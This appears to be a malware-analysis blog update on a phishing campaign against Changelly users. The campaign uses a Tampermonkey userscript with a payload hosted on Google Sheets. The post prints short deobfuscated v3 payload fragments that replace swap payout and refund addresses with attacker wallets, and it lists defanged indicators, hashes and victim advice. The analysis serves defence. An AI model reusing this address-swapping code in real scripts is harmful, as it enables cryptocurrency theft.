---
title: "Update to SwapVeil"
date: 2026-12-20 20:46:00 +0700
author: offse7
categories: [Malware Analysis]
tags: [malware, phishing, campaign, fake-exploit, changelly, pastebin, tampermonkey, update]
description: Update on the phishing campaign targeting changelly users [15-December-2026 - Ongoing]
image:
  path: assets/img/forest2.png
  alt: image of monkey
---

Last updated: 20th of December 2026  
Known Start: 15th of December 2026  
Known End: Ongoing

## Intro and Fluff
Today, around 14:36 +0700, the actor has updated their payload, to which I will name it as v3. Correct, v3 and not v2. A minor update appeared on the old Sheet shortly before the relaunch, but it still replaced the deposit address. As such, I will only discuss v3 as the change is bizarre.

Moe or less, the attack went from changing swapping state from Victim -> Attacker to Victim -> Changelly -> Attacker. 

## Payload V3
```js
const _0x5f3f5d = /\/v2\/c2c\/transactions\/[a-z0-9]+/i.test(_0x29cc4b);
if (_0x5f3f5d) {
        return _0x4cbbe6;
}
```
*Fig 1: Instead of direct address, it instead lets the transaction through*

```js
bv.payinAddress = bz;
bv.qrCode = bz;
```
*Fig 2: From v1, they removed this part in v3*

```js
const _0x37e2cf = JSON.parse(_0x3eec5c); // swap
const _0x13d8d6 = (_0x37e2cf.from || "").toLowerCase(); // from = swap.form
const _0x4eeae5 = (_0x37e2cf.to || "").toLowerCase(); // to = swap.to
_0x37e2cf.payoutAddress = _0x33676d(_0x4eeae5); // getAttackerWallet(to)
_0x37e2cf.refundAddress = _0x33676d(_0x13d8d6); // getAttackerWallet(from)
```
*Fig 3: The payout and refund addresses are both replaced*

V1 and V2 also changed the payout address, but used a wallet for the coin being sent instead of the one being received, so it was often invalid. The theft relied on the fake deposit address instead. V3 corrects this and makes the payout address the main method. So now it doesn't matter if the swap succeeds or fails, both the payout and any refund are set to go to the actor.

A minor update appeared on the old Google Sheet, where the payload is hosted, shortly before the relaunch, but it still replaced the deposit address. V3 is hosted on a new Google Sheet.

## Related Works
See [here](https://off5e7.github.io/posts/SwapVeil/#related-works)

## Advice 
- If you installed the script, remove it from Tampermonkey. Do not make any swaps with it.
- If you already did, contact Changelly right away with your transaction ID. The swap or refund may still be stoppable.


## Indicators of Compromise

### Infrastructure

| Type | Value |
|---|---|
| Payload V3 (Google Sheet) | `hxxps://docs[.]google[.]com/spreadsheets/d/1Gnqegy7BfcShPf5eTShPjKpGP7mwJuIQPoHLIgQmg84` |
| Loader 2.3 (Google Doc) | `hxxps://docs[.]google[.]com/document/d/1sMeYg4QHT0bvDmfxIK8UhqBrF2tKN09MWSCYxbqdc74` |
| Guide (Google Doc) | `hxxps://docs[.]google[.]com/document/d/1AFTeFYz7Y2VicXLKA3_Jdsycg7z9jghN82LUYEr7VU4` |

### Hashes (SHA-256)

| File | Value |
|---|---|
| Loader 2.3 | `94a62bc0293a650cc3cccea91feb0c4def3744b6987582f82795da3a2f6a0b17` |
| V2, raw Google Sheets response | `03ab88e514fb975808af80df1d7c49c5cb7401437356a2b173e759cc7f1e0c4f` |
| V2, extracted | `d7c9f165ebb4f6e7306fe2e1d08620f300d52a159e93c634ca8140924f51f967` |
| V3, raw Google Sheets response | `d958478bdfd2d7517a629598abf89a0a64a8b673d1d022e7c23609c0b24a1633` |
| V3, extracted | `92096c83c72c629eb13c569b70feb0b60c23f19ef5c06ff55b26d9ae6eade32f` |

### Wallets

The 44 wallets are unchanged. See [the first post](https://off5e7.github.io/posts/SwapVeil/#wallets).

## References

- victormeloasm, Changelly Browser Crypto Hijacker: <https://github.com/victormeloasm/anotherbitcoinmalware>
- ThreatMon, The Fake Changelly Exploit That Swaps Your Wallet Address: <https://threatmon.io/make-500-in-30-minutes-the-fake-changelly-exploit-that-swaps-your-wallet-address/>
- Cisco Talos, ClickFix moves into the browser: <https://blog.talosintelligence.com/clickfix-moves-into-the-browser/>
- Cisco Talos indicators: <https://github.com/Cisco-Talos/IOCs/tree/main/2026/09>
- webcrack, used for deobfuscation: <https://github.com/j4k0xb/webcrack>

## Author Notes (not too important)

This is the first update I've followed through. Google is taking a millenium to response. New YARA rules and samples will be added soon.

Author: offse7  
Contact: mallse7@proton.me  
PGP fingerprint: EDAE 2B21 51E5 2015 712C 63EB EC22 3636 4C45 FDFA
